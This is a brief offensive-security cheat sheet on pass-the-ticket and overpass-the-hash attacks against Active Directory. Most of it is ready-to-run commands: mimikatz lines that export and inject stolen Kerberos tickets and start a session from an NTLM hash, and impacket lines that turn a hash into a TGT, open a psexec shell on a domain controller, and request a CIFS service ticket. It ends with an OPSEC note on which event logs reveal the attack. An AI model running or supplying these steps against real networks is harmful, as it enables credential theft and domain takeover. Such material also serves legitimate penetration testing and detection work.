# Pass-the-Ticket and Overpass-the-Hash

Pass-the-ticket (PtT) injects a stolen Kerberos TGT or TGS into your session,
letting you authenticate as the ticket owner. Overpass-the-hash converts an
NTLM hash into a Kerberos ticket, giving you Kerberos-based access from a
hash alone.

Export tickets from memory with mimikatz:

```powershell
# List all Kerberos tickets in memory
sekurlsa::tickets /export

# Inject a stolen TGT into the current session
kerberos::ptt C:\tickets\admin_krbtgt.kirbi
```

Overpass-the-hash -- request a Kerberos TGT using an NTLM hash:

```powershell
# Overpass-the-hash: create a new logon session with the hash
sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /run:powershell.exe
```

From Linux using impacket:

```bash
# Request a TGT with a hash (overpass-the-hash)
impacket-getTGT -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator

# Set the ticket in the environment
export KRB5CCNAME=administrator.ccache

# Use the ticket with psexec
impacket-psexec -k -no-pass corp.local/administrator@dc01.corp.local
```

Request a service ticket for a specific SPN:

```bash
# Get a TGS for CIFS service on a target
impacket-getST -spn cifs/fileserver.corp.local -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator
```

OPSEC note: Kerberos authentication generates event 4768 (TGT request) and
4769 (TGS request). Overpass-the-hash produces an anomalous 4768 with RC4
encryption when AES is the domain default -- this is a known detection signal.

---
